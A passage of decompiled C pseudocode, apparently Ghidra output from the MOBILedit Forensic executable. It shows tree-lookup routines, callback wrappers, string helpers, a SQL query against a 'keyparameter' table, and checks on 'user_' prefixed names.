      goto LAB_140431aa7;
    }
  }
  else if (uVar3 != 0x60000000) {
    if (uVar3 == 0x70000000) {
      puVar7 = (undefined8 *)((undefined8 *)*param_1)[1];
      cVar2 = *(char *)((longlong)puVar7 + 0x19);
      puVar6 = (undefined8 *)*param_1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar7 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar7[2];
          puVar7 = puVar6;
        }
        else {
          puVar4 = (undefined8 *)*puVar7;
        }
        puVar6 = puVar7;
        puVar7 = puVar4;
        cVar2 = *(char *)((longlong)puVar4 + 0x19);
      }
      if ((*(char *)((longlong)puVar6 + 0x19) == '\0') && (*(uint *)(puVar6 + 4) <= param_2)) {
        return 1;
      }
      return 0;
    }
    if (uVar3 != 0xa0000000) {
      return 0;
    }
  }
  puVar7 = (undefined8 *)*param_1;
  puVar6 = (undefined8 *)puVar7[1];
  cVar1 = *(char *)((longlong)puVar6 + 0x19);
  puVar4 = puVar7;
  puVar8 = puVar6;
  cVar2 = cVar1;
  while (cVar2 == '\0') {
    if (*(uint *)(puVar8 + 4) < param_2) {
      puVar5 = (undefined8 *)puVar8[2];
      puVar8 = puVar4;
    }
    else {
      puVar5 = (undefined8 *)*puVar8;
    }
    puVar4 = puVar8;
    puVar8 = puVar5;
    cVar2 = *(char *)((longlong)puVar5 + 0x19);
  }
  if ((*(char *)((longlong)puVar4 + 0x19) != '\0') ||
     (puVar8 = puVar7, param_2 < *(uint *)(puVar4 + 4))) {
    return DAT_1434e8b58;
  }
  while (cVar1 == '\0') {
    if (*(uint *)(puVar6 + 4) < param_2) {
      puVar4 = (undefined8 *)puVar6[2];
      puVar6 = puVar8;
    }
    else {
      puVar4 = (undefined8 *)*puVar6;
    }
    puVar8 = puVar6;
    puVar6 = puVar4;
    cVar1 = *(char *)((longlong)puVar4 + 0x19);
  }
LAB_140431aa7:
  if ((*(char *)((longlong)puVar8 + 0x19) != '\0') || (param_2 < *(uint *)(puVar8 + 4))) {
    puVar8 = puVar7;
  }
  return *(undefined4 *)(puVar8 + 6);
}


/* [VA: 0x140431ad0 | MOBILeditForensic.exe.c:690784] */
undefined4 FUN_140431ad0(longlong *param_1,uint param_2)

{
  char cVar1;
  char cVar2;
  uint uVar3;
  undefined8 *puVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  undefined8 *puVar8;
  
  uVar3 = param_2 & 0xf0000000;
  if (uVar3 < 0x50000001) {
    if (uVar3 != 0x50000000) {
      if ((uVar3 + 0xf0000000 & 0xcfffffff) != 0) {
        return 0;
      }
      puVar7 = (undefined8 *)*param_1;
      puVar6 = (undefined8 *)puVar7[1];
      cVar1 = *(char *)((longlong)puVar6 + 0x19);
      puVar4 = puVar7;
      puVar8 = puVar6;
      cVar2 = cVar1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar8 + 4) < param_2) {
          puVar5 = (undefined8 *)puVar8[2];
          puVar8 = puVar4;
        }
        else {
          puVar5 = (undefined8 *)*puVar8;
        }
        puVar4 = puVar8;
        puVar8 = puVar5;
        cVar2 = *(char *)((longlong)puVar5 + 0x19);
      }
      if (*(char *)((longlong)puVar4 + 0x19) != '\0') {
        return DAT_1434e8b58;
      }
      puVar8 = puVar7;
      if (param_2 < *(uint *)(puVar4 + 4)) {
        return DAT_1434e8b58;
      }
      while (cVar1 == '\0') {
        if (*(uint *)(puVar6 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar6[2];
          puVar6 = puVar8;
        }
        else {
          puVar4 = (undefined8 *)*puVar6;
        }
        puVar8 = puVar6;
        puVar6 = puVar4;
        cVar1 = *(char *)((longlong)puVar4 + 0x19);
      }
      goto LAB_140431c17;
    }
  }
  else if (uVar3 != 0x60000000) {
    if (uVar3 == 0x70000000) {
      puVar7 = (undefined8 *)((undefined8 *)*param_1)[1];
      cVar2 = *(char *)((longlong)puVar7 + 0x19);
      puVar6 = (undefined8 *)*param_1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar7 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar7[2];
          puVar7 = puVar6;
        }
        else {
          puVar4 = (undefined8 *)*puVar7;
        }
        puVar6 = puVar7;
        puVar7 = puVar4;
        cVar2 = *(char *)((longlong)puVar4 + 0x19);
      }
      if ((*(char *)((longlong)puVar6 + 0x19) == '\0') && (*(uint *)(puVar6 + 4) <= param_2)) {
        return 1;
      }
      return 0;
    }
    if (uVar3 != 0xa0000000) {
      return 0;
    }
  }
  puVar7 = (undefined8 *)*param_1;
  puVar6 = (undefined8 *)puVar7[1];
  cVar1 = *(char *)((longlong)puVar6 + 0x19);
  puVar4 = puVar7;
  puVar8 = puVar6;
  cVar2 = cVar1;
  while (cVar2 == '\0') {
    if (*(uint *)(puVar8 + 4) < param_2) {
      puVar5 = (undefined8 *)puVar8[2];
      puVar8 = puVar4;
    }
    else {
      puVar5 = (undefined8 *)*puVar8;
    }
    puVar4 = puVar8;
    puVar8 = puVar5;
    cVar2 = *(char *)((longlong)puVar5 + 0x19);
  }
  if ((*(char *)((longlong)puVar4 + 0x19) != '\0') ||
     (puVar8 = puVar7, param_2 < *(uint *)(puVar4 + 4))) {
    return DAT_1434e8b58;
  }
  while (cVar1 == '\0') {
    if (*(uint *)(puVar6 + 4) < param_2) {
      puVar4 = (undefined8 *)puVar6[2];
      puVar6 = puVar8;
    }
    else {
      puVar4 = (undefined8 *)*puVar6;
    }
    puVar8 = puVar6;
    puVar6 = puVar4;
    cVar1 = *(char *)((longlong)puVar4 + 0x19);
  }
LAB_140431c17:
  if ((*(char *)((longlong)puVar8 + 0x19) != '\0') || (param_2 < *(uint *)(puVar8 + 4))) {
    puVar8 = puVar7;
  }
  return *(undefined4 *)(puVar8 + 6);
}


/* [VA: 0x140431c40 | MOBILeditForensic.exe.c:690911] */
undefined4 FUN_140431c40(longlong *param_1,uint param_2)

{
  char cVar1;
  char cVar2;
  uint uVar3;
  undefined8 *puVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  undefined8 *puVar8;
  
  uVar3 = param_2 & 0xf0000000;
  if (uVar3 < 0x50000001) {
    if (uVar3 != 0x50000000) {
      if ((uVar3 + 0xf0000000 & 0xcfffffff) != 0) {
        return 0;
      }
      puVar7 = (undefined8 *)*param_1;
      puVar6 = (undefined8 *)puVar7[1];
      cVar1 = *(char *)((longlong)puVar6 + 0x19);
      puVar4 = puVar7;
      puVar8 = puVar6;
      cVar2 = cVar1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar8 + 4) < param_2) {
          puVar5 = (undefined8 *)puVar8[2];
          puVar8 = puVar4;
        }
        else {
          puVar5 = (undefined8 *)*puVar8;
        }
        puVar4 = puVar8;
        puVar8 = puVar5;
        cVar2 = *(char *)((longlong)puVar5 + 0x19);
      }
      if (*(char *)((longlong)puVar4 + 0x19) != '\0') {
        return DAT_1434e8b58;
      }
      puVar8 = puVar7;
      if (param_2 < *(uint *)(puVar4 + 4)) {
        return DAT_1434e8b58;
      }
      while (cVar1 == '\0') {
        if (*(uint *)(puVar6 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar6[2];
          puVar6 = puVar8;
        }
        else {
          puVar4 = (undefined8 *)*puVar6;
        }
        puVar8 = puVar6;
        puVar6 = puVar4;
        cVar1 = *(char *)((longlong)puVar4 + 0x19);
      }
      goto LAB_140431d87;
    }
  }
  else if (uVar3 != 0x60000000) {
    if (uVar3 == 0x70000000) {
      puVar7 = (undefined8 *)((undefined8 *)*param_1)[1];
      cVar2 = *(char *)((longlong)puVar7 + 0x19);
      puVar6 = (undefined8 *)*param_1;
      while (cVar2 == '\0') {
        if (*(uint *)(puVar7 + 4) < param_2) {
          puVar4 = (undefined8 *)puVar7[2];
          puVar7 = puVar6;
        }
        else {
          puVar4 = (undefined8 *)*puVar7;
        }
        puVar6 = puVar7;
        puVar7 = puVar4;
        cVar2 = *(char *)((longlong)puVar4 + 0x19);
      }
      if ((*(char *)((longlong)puVar6 + 0x19) == '\0') && (*(uint *)(puVar6 + 4) <= param_2)) {
        return 1;
      }
      return 0;
    }
    if (uVar3 != 0xa0000000) {
      return 0;
    }
  }
  puVar7 = (undefined8 *)*param_1;
  puVar6 = (undefined8 *)puVar7[1];
  cVar1 = *(char *)((longlong)puVar6 + 0x19);
  puVar4 = puVar7;
  puVar8 = puVar6;
  cVar2 = cVar1;
  while (cVar2 == '\0') {
    if (*(uint *)(puVar8 + 4) < param_2) {
      puVar5 = (undefined8 *)puVar8[2];
      puVar8 = puVar4;
    }
    else {
      puVar5 = (undefined8 *)*puVar8;
    }
    puVar4 = puVar8;
    puVar8 = puVar5;
    cVar2 = *(char *)((longlong)puVar5 + 0x19);
  }
  if ((*(char *)((longlong)puVar4 + 0x19) != '\0') ||
     (puVar8 = puVar7, param_2 < *(uint *)(puVar4 + 4))) {
    return DAT_1434e8b58;
  }
  while (cVar1 == '\0') {
    if (*(uint *)(puVar6 + 4) < param_2) {
      puVar4 = (undefined8 *)puVar6[2];
      puVar6 = puVar8;
    }
    else {
      puVar4 = (undefined8 *)*puVar6;
    }
    puVar8 = puVar6;
    puVar6 = puVar4;
    cVar1 = *(char *)((longlong)puVar4 + 0x19);
  }
LAB_140431d87:
  if ((*(char *)((longlong)puVar8 + 0x19) != '\0') || (param_2 < *(uint *)(puVar8 + 4))) {
    puVar8 = puVar7;
  }
  return *(undefined4 *)(puVar8 + 6);
}


/* [VA: 0x140431db0 | MOBILeditForensic.exe.c:691038] */
undefined8 FUN_140431db0(longlong *param_1,undefined8 *param_2,undefined8 param_3,longlong *param_4)

{
  longlong *plVar1;
  char cVar2;
  undefined8 *puVar3;
  undefined8 uVar4;
  
  puVar3 = FUN_140441180(param_1,param_2);
  if ((puVar3 != (undefined8 *)0x0) && (*(char *)(puVar3 + 4) == '\0')) {
    plVar1 = (longlong *)param_4[7];
    if (plVar1 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    cVar2 = (**(code **)(*plVar1 + 0x10))(plVar1,puVar3);
    if (cVar2 != '\0') {
      uVar4 = 1;
      goto LAB_140431df0;
    }
  }
  uVar4 = 0;
LAB_140431df0:
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    (**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return uVar4;
}


/* [VA: 0x140431e30 | MOBILeditForensic.exe.c:691071] */
undefined8
FUN_140431e30(longlong *param_1,undefined8 *param_2,undefined4 *param_3,longlong *param_4)

{
  longlong *plVar1;
  uint *puVar2;
  uint *puVar3;
  
  puVar2 = (uint *)FUN_140441180(param_1,param_2);
  puVar3 = puVar2;
  if ((puVar2 != (uint *)0x0) && ((char)puVar2[8] == '\0')) {
    plVar1 = (longlong *)param_4[7];
    if (plVar1 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    puVar3 = (uint *)(**(code **)(*plVar1 + 0x10))(plVar1,puVar2);
    if ((char)puVar3 != '\0') {
      if (param_3 != (undefined4 *)0x0) {
        puVar3 = (uint *)(ulonglong)*puVar2;
        *param_3 = *puVar2;
      }
      plVar1 = (longlong *)param_4[7];
      if (plVar1 != (longlong *)0x0) {
        puVar3 = (uint *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
        param_4[7] = 0;
      }
      return CONCAT71((int7)((ulonglong)puVar3 >> 8),1);
    }
  }
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    puVar3 = (uint *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return (ulonglong)puVar3 & 0xffffffffffffff00;
}


/* [VA: 0x140431ee0 | MOBILeditForensic.exe.c:691111] */
undefined8
FUN_140431ee0(longlong *param_1,undefined8 *param_2,undefined4 *param_3,longlong *param_4)

{
  longlong *plVar1;
  uint *puVar2;
  uint *puVar3;
  
  puVar2 = (uint *)FUN_140441180(param_1,param_2);
  puVar3 = puVar2;
  if ((puVar2 != (uint *)0x0) && ((char)puVar2[8] == '\0')) {
    plVar1 = (longlong *)param_4[7];
    if (plVar1 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    puVar3 = (uint *)(**(code **)(*plVar1 + 0x10))(plVar1,puVar2);
    if ((char)puVar3 != '\0') {
      if (param_3 != (undefined4 *)0x0) {
        puVar3 = (uint *)(ulonglong)*puVar2;
        *param_3 = *puVar2;
      }
      plVar1 = (longlong *)param_4[7];
      if (plVar1 != (longlong *)0x0) {
        puVar3 = (uint *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
        param_4[7] = 0;
      }
      return CONCAT71((int7)((ulonglong)puVar3 >> 8),1);
    }
  }
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    puVar3 = (uint *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return (ulonglong)puVar3 & 0xffffffffffffff00;
}


/* [VA: 0x140431f90 | MOBILeditForensic.exe.c:691151] */
undefined8 FUN_140431f90(longlong *param_1,undefined8 *param_2,longlong param_3,longlong *param_4)

{
  longlong *plVar1;
  longlong *plVar2;
  
  plVar1 = FUN_140441180(param_1,param_2);
  plVar2 = plVar1;
  if ((plVar1 != (longlong *)0x0) && ((char)plVar1[4] == '\0')) {
    plVar2 = (longlong *)param_4[7];
    if (plVar2 == (longlong *)0x0) {
                    // WARNING: Subroutine does not return
      std::_Xbad_function_call();
    }
    plVar2 = (longlong *)(**(code **)(*plVar2 + 0x10))(plVar2,plVar1);
    if ((char)plVar2 != '\0') {
      if (param_3 != 0) {
        plVar2 = (longlong *)CONCAT71((int7)((ulonglong)plVar2 >> 8),*plVar1 != 0);
        *(bool *)param_3 = *plVar1 != 0;
      }
      plVar1 = (longlong *)param_4[7];
      if (plVar1 != (longlong *)0x0) {
        plVar2 = (longlong *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
        param_4[7] = 0;
      }
      return CONCAT71((int7)((ulonglong)plVar2 >> 8),1);
    }
  }
  plVar1 = (longlong *)param_4[7];
  if (plVar1 != (longlong *)0x0) {
    plVar2 = (longlong *)(**(code **)(*plVar1 + 0x20))(plVar1,plVar1 != param_4);
    param_4[7] = 0;
  }
  return (ulonglong)plVar2 & 0xffffffffffffff00;
}


/* [VA: 0x140432140 | MOBILeditForensic.exe.c:691189] */
undefined8 FUN_140432140(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  undefined8 *puVar2;
  char cVar3;
  longlong *plVar4;
  longlong *plVar5;
  undefined8 uVar6;
  longlong *local_res8;
  undefined8 local_38;
  undefined8 uStack_30;
  undefined8 local_28 [4];
  
  plVar4 = (longlong *)FUN_140e361a4(0x58);
  local_res8 = plVar4;
  if (plVar4 == (longlong *)0x0) {
    plVar4 = (longlong *)0x0;
  }
  else {
    plVar5 = FUN_140293c50(local_28,param_2);
    if (param_1[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_1[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_38 = *param_1;
    uStack_30 = param_1[1];
    plVar4 = FUN_140435c20(plVar4,&local_38,param_1 + 2,plVar5);
  }
  cVar3 = (**(code **)(*plVar4 + 8))(plVar4);
  if (cVar3 == '\0') {
    uVar6 = 0;
  }
  else {
    puVar2 = (undefined8 *)param_1[5];
    if (puVar2 == (undefined8 *)param_1[6]) {
      local_res8 = plVar4;
      FUN_1404215c0(param_1 + 4,puVar2,&local_res8);
    }
    else {
      local_res8 = (longlong *)0x0;
      *puVar2 = plVar4;
      param_1[5] = param_1[5] + 8;
    }
    if (local_res8 != (longlong *)0x0) {
      (**(code **)*local_res8)(local_res8,1);
    }
    uVar6 = 1;
    plVar4 = (longlong *)0x0;
  }
  if (plVar4 != (longlong *)0x0) {
    (**(code **)*plVar4)(plVar4,1);
  }
  return uVar6;
}


/* [VA: 0x140432250 | MOBILeditForensic.exe.c:691249] */
undefined8 FUN_140432250(undefined8 *param_1,undefined8 *param_2)

{
  undefined8 *puVar1;
  char cVar2;
  longlong *plVar3;
  undefined8 uVar4;
  longlong *local_res8;
  longlong *local_res18;
  
  FUN_140432ed0(&local_res18,param_1,param_1 + 2,param_2);
  plVar3 = local_res18;
  cVar2 = (**(code **)(*local_res18 + 8))(local_res18);
  if (cVar2 == '\0') {
    uVar4 = 0;
  }
  else {
    local_res18 = (longlong *)0x0;
    local_res8 = plVar3;
    puVar1 = (undefined8 *)param_1[5];
    if (puVar1 == (undefined8 *)param_1[6]) {
      FUN_1404215c0(param_1 + 4,puVar1,&local_res8);
    }
    else {
      local_res8 = (longlong *)0x0;
      *puVar1 = plVar3;
      param_1[5] = param_1[5] + 8;
    }
    if (local_res8 != (longlong *)0x0) {
      (**(code **)*local_res8)(local_res8,1);
    }
    uVar4 = 1;
    plVar3 = (longlong *)0x0;
  }
  if (plVar3 != (longlong *)0x0) {
    (**(code **)*plVar3)(plVar3,1);
  }
  return uVar4;
}


/* [VA: 0x140432310 | MOBILeditForensic.exe.c:691291] */
undefined8 * FUN_140432310(longlong *param_1,undefined8 *param_2,undefined4 *param_3)

{
  longlong lVar1;
  longlong *plVar2;
  longlong *plVar3;
  uint uVar4;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  uint uStack_30;
  undefined4 uStack_2c;
  
  lVar1 = *param_1;
  uVar4 = 0;
  plStack_40 = (longlong *)0x0;
  local_48 = param_1;
  plVar2 = (longlong *)FUN_140e361a4(0x58);
  *(undefined4 *)(plVar2 + 4) = *param_3;
  *(undefined4 *)(plVar2 + 5) = param_3[2];
  plVar2[6] = *(longlong *)(param_3 + 4);
  plStack_40 = plVar2;
  FUN_140293c50(plVar2 + 7,(undefined8 *)(param_3 + 6));
  *plVar2 = lVar1;
  plVar2[1] = lVar1;
  plVar2[2] = lVar1;
  *(undefined2 *)(plVar2 + 3) = 0;
  local_38 = *(longlong **)(*param_1 + 8);
  if (*(char *)((longlong)local_38 + 0x19) == '\0') {
    plVar3 = local_38;
    do {
      local_38 = plVar3;
      if (*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4)) {
        plVar3 = (longlong *)*local_38;
      }
      else {
        plVar3 = (longlong *)local_38[2];
      }
    } while (*(char *)((longlong)plVar3 + 0x19) == '\0');
    uVar4 = (uint)(*(uint *)(plVar2 + 4) < *(uint *)(local_38 + 4));
  }
  uStack_30 = uVar4;
  if (param_1[1] != 0x2e8ba2e8ba2e8ba) {
    plStack_40 = (longlong *)CONCAT44(uStack_2c,uVar4);
    local_48 = local_38;
    plVar2 = FUN_14043d070(param_1,(longlong *)&local_48,plVar2);
    *param_2 = plVar2;
    return param_2;
  }
                    // WARNING: Subroutine does not return
  FUN_14010ca90();
}


/* [VA: 0x140432420 | MOBILeditForensic.exe.c:691346] */
longlong *
FUN_140432420(longlong *param_1,longlong *param_2,longlong param_3,void *param_4,void *param_5)

{
  void *_Src;
  ulonglong uVar1;
  ulonglong uVar2;
  longlong *plVar3;
  ulonglong uVar4;
  size_t _Size;
  ulonglong uVar5;
  
  uVar1 = param_1[3];
  plVar3 = param_1;
  if (0xf < uVar1) {
    plVar3 = (longlong *)*param_1;
  }
  uVar4 = param_3 - (longlong)plVar3;
  uVar2 = param_1[2];
  uVar5 = (longlong)param_5 - (longlong)param_4;
  if (uVar2 < uVar4) {
                    // WARNING: Subroutine does not return
    FUN_140313790();
  }
  if (uVar1 - uVar2 < uVar5) {
    FUN_140404e80(param_1,uVar5,(ulonglong)param_5 & 0xff,uVar4,param_4,uVar5);
  }
  else {
    param_1[2] = uVar2 + uVar5;
    plVar3 = param_1;
    if (0xf < uVar1) {
      plVar3 = (longlong *)*param_1;
    }
    _Src = (void *)((longlong)plVar3 + uVar4);
    _Size = uVar5;
    if ((_Src < param_5) && (param_4 <= (void *)((longlong)plVar3 + uVar2))) {
      if (param_4 < _Src) {
        _Size = (longlong)_Src - (longlong)param_4;
      }
      else {
        _Size = 0;
      }
    }
    memmove((void *)((longlong)_Src + uVar5),_Src,(uVar2 - uVar4) + 1);
    memcpy(_Src,param_4,_Size);
    memcpy((void *)(_Size + (longlong)_Src),(void *)(_Size + uVar5 + (longlong)param_4),
           uVar5 - _Size);
  }
  if (0xf < (ulonglong)param_1[3]) {
    param_1 = (longlong *)*param_1;
  }
  *param_2 = (longlong)param_1 + uVar4;
  return param_2;
}


/* [VA: 0x140432550 | MOBILeditForensic.exe.c:691403] */
void FUN_140432550(undefined8 *param_1,undefined8 *param_2,longlong *param_3,undefined8 param_4)

{
  char cVar1;
  code *pcVar2;
  longlong *plVar3;
  longlong lVar4;
  longlong *plVar5;
  longlong lVar6;
  undefined8 *puVar7;
  longlong *local_28;
  longlong local_20;
  longlong **local_18;
  longlong **local_10;
  
  pcVar2 = (code *)*param_1;
  local_28 = (longlong *)0x0;
  local_20 = 0;
  local_18 = &local_28;
  local_10 = &local_28;
  local_28 = (longlong *)FUN_140e361a4(0x68);
  *local_28 = (longlong)local_28;
  local_28[1] = (longlong)local_28;
  local_28[2] = (longlong)local_28;
  *(undefined2 *)(local_28 + 3) = 0x101;
  puVar7 = FUN_140420610(&local_28,*(undefined8 **)(*param_3 + 8),local_28,param_4);
  local_28[1] = (longlong)puVar7;
  local_20 = param_3[1];
  plVar3 = (longlong *)local_28[1];
  if (*(char *)((longlong)plVar3 + 0x19) == '\0') {
    cVar1 = *(char *)(*plVar3 + 0x19);
    plVar5 = (longlong *)*plVar3;
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*plVar5 + 0x19);
      plVar3 = plVar5;
      plVar5 = (longlong *)*plVar5;
    }
    *local_28 = (longlong)plVar3;
    lVar4 = *(longlong *)(local_28[1] + 0x10);
    cVar1 = *(char *)(lVar4 + 0x19);
    lVar6 = local_28[1];
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*(longlong *)(lVar4 + 0x10) + 0x19);
      lVar6 = lVar4;
      lVar4 = *(longlong *)(lVar4 + 0x10);
    }
    local_28[2] = lVar6;
  }
  else {
    *local_28 = (longlong)local_28;
    local_28[2] = (longlong)local_28;
  }
  (*pcVar2)(*param_2,&local_28);
  return;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140432700 | MOBILeditForensic.exe.c:691463] */
undefined8 FUN_140432700(longlong *param_1,undefined8 *param_2)

{
  longlong lVar1;
  longlong lVar2;
  undefined8 uVar3;
  void *pvVar4;
  undefined1 auStack_c8 [32];
  ulonglong local_a8;
  undefined8 *puStack_a0;
  char *local_98;
  undefined8 uStack_90;
  undefined ***local_88;
  undefined **local_80;
  code *local_78;
  undefined ***local_48;
  undefined8 local_40;
  undefined8 local_38;
  void *local_30 [3];
  ulonglong local_18;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStack_c8;
  lVar1 = *param_1;
  lVar2 = param_1[1];
  local_88 = &local_80;
  local_80 = std::_Func_impl_no_alloc<>::vftable;
  local_78 = FUN_140446d60;
  local_48 = &local_80;
  local_38 = *param_2;
  local_40 = 0x3000000000000000;
  puStack_a0 = &local_40;
  local_a8 = 1;
  local_98 = 
  "\n\t\t\t\t\tSELECT\n\t\t\t\t\t\tkp.tag,\n\t\t\t\t\t\tkp.data\n\t\t\t\t\tFROM keyparameter kp\n\t\t\t\t\tWHERE kp.keyentryid = {}"
  ;
  uStack_90 = 0x60;
  FUN_140433830(local_30,(longlong *)&local_98,&local_a8);
  uVar3 = FUN_140484540(lVar1,local_30,(longlong *)&local_80,lVar2 + 0x30);
  if (0xf < local_18) {
    pvVar4 = local_30[0];
    if ((0xfff < local_18 + 1) &&
       (pvVar4 = *(void **)((longlong)local_30[0] + -8),
       0x1f < (ulonglong)((longlong)local_30[0] + (-8 - (longlong)pvVar4)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    uVar3 = thunk_FUN_140e3676c(pvVar4);
  }
  return CONCAT71((int7)((ulonglong)uVar3 >> 8),1);
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140432840 | MOBILeditForensic.exe.c:691519] */
undefined8 FUN_140432840(longlong *param_1,undefined8 *param_2)

{
  int iVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  undefined8 ****ppppuVar4;
  bool bVar5;
  undefined8 uVar6;
  undefined1 auStackY_78 [32];
  byte local_38;
  undefined8 ***local_30 [2];
  ulonglong local_20;
  ulonglong local_18;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStackY_78;
  bVar5 = false;
  puVar3 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar3 = (undefined8 *)*param_2;
  }
  if (param_2[2] == 6) {
    iVar1 = memcmp(puVar3,"user_0",6);
    if (iVar1 == 0) {
      uVar6 = 1;
      goto LAB_140432944;
    }
  }
  puVar3 = (undefined8 *)*param_1;
  if (0x7fffffffffffffff - puVar3[2] < 5) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  puVar2 = puVar3;
  if (0xf < (ulonglong)puVar3[3]) {
    puVar2 = (undefined8 *)*puVar3;
  }
  FUN_140434dc0(local_30,(ulonglong)local_38,puVar3,"user_",5,puVar2,puVar3[2]);
  bVar5 = true;
  puVar3 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar3 = (undefined8 *)*param_2;
  }
  ppppuVar4 = local_30;
  if (0xf < local_18) {
    ppppuVar4 = (undefined8 ****)local_30[0];
  }
  if ((ulonglong)param_2[2] <= local_20) {
    iVar1 = memcmp(ppppuVar4,puVar3,param_2[2]);
    if (iVar1 == 0) {
      uVar6 = 1;
      goto LAB_140432944;
    }
  }
  uVar6 = 0;
LAB_140432944:
  if ((bVar5) && (0xf < local_18)) {
    ppppuVar4 = (undefined8 ****)local_30[0];
    if ((0xfff < local_18 + 1) &&
       (ppppuVar4 = (undefined8 ****)local_30[0][-1],
       0x1f < (ulonglong)((longlong)local_30[0] + (-8 - (longlong)ppppuVar4)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(ppppuVar4);
  }
  return uVar6;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140432a50 | MOBILeditForensic.exe.c:691593] */
undefined8 FUN_140432a50(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  int iVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  undefined8 ****ppppuVar5;
  bool bVar6;
  undefined8 uVar7;
  undefined1 auStackY_78 [32];
  byte local_38;
  undefined8 ***local_30 [2];
  ulonglong local_20;
  ulonglong local_18;
  ulonglong local_10;
  
  local_10 = DAT_143526600 ^ (ulonglong)auStackY_78;
  plVar1 = (longlong *)*param_1;
  bVar6 = false;
  puVar4 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar4 = (undefined8 *)*param_2;
  }
  if (param_2[2] == 6) {
    iVar2 = memcmp(puVar4,"user_0",6);
    if (iVar2 == 0) {
      uVar7 = 1;
      goto LAB_140432b54;
    }
  }
  puVar4 = (undefined8 *)*plVar1;
  if (0x7fffffffffffffff - puVar4[2] < 5) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  puVar3 = puVar4;
  if (0xf < (ulonglong)puVar4[3]) {
    puVar3 = (undefined8 *)*puVar4;
  }
  FUN_140434dc0(local_30,(ulonglong)local_38,puVar4,"user_",5,puVar3,puVar4[2]);
  bVar6 = true;
  puVar4 = param_2;
  if (0xf < (ulonglong)param_2[3]) {
    puVar4 = (undefined8 *)*param_2;
  }
  ppppuVar5 = local_30;
  if (0xf < local_18) {
    ppppuVar5 = (undefined8 ****)local_30[0];
  }
  if ((ulonglong)param_2[2] <= local_20) {
    iVar2 = memcmp(ppppuVar5,puVar4,param_2[2]);
    if (iVar2 == 0) {
      uVar7 = 1;
      goto LAB_140432b54;
    }
  }
  uVar7 = 0;
LAB_140432b54:
  if ((bVar6) && (0xf < local_18)) {
    ppppuVar5 = (undefined8 ****)local_30[0];
    if ((0xfff < local_18 + 1) &&
       (ppppuVar5 = (undefined8 ****)local_30[0][-1],
       0x1f < (ulonglong)((longlong)local_30[0] + (-8 - (longlong)ppppuVar5)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(ppppuVar5);
  }
  return uVar7;
}


/* [VA: 0x140432cb0 | MOBILeditForensic.exe.c:691667] */
undefined8 *
FUN_140432cb0(undefined8 *param_1,undefined4 *param_2,undefined8 *param_3,undefined8 *param_4)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  param_1[1] = 0;
  param_1[2] = 0;
  *param_1 = 0;
  *(undefined4 *)(param_1 + 3) = *param_2;
  *param_1 = 0x2000000000000000;
  param_1[1] = 4;
  *(undefined8 *)((longlong)param_1 + 0x1c) = *param_3;
  param_1[1] = param_1[1] & 0xfffffffffffffff;
  param_1[1] = param_1[1] | 0x3000000000000000;
  param_1[2] = 0xc;
  puVar2 = param_4;
  if (0xf < (ulonglong)param_4[3]) {
    puVar2 = (undefined8 *)*param_4;
  }
  uVar1 = param_4[2];
  *(undefined8 **)((longlong)param_1 + 0x24) = puVar2;
  *(undefined8 *)((longlong)param_1 + 0x2c) = uVar1;
  param_1[2] = param_1[2] & 0xfffffffffffffff;
  param_1[2] = param_1[2] | 0xc000000000000000;
  return param_1;
}


/* [VA: 0x140432d50 | MOBILeditForensic.exe.c:691698] */
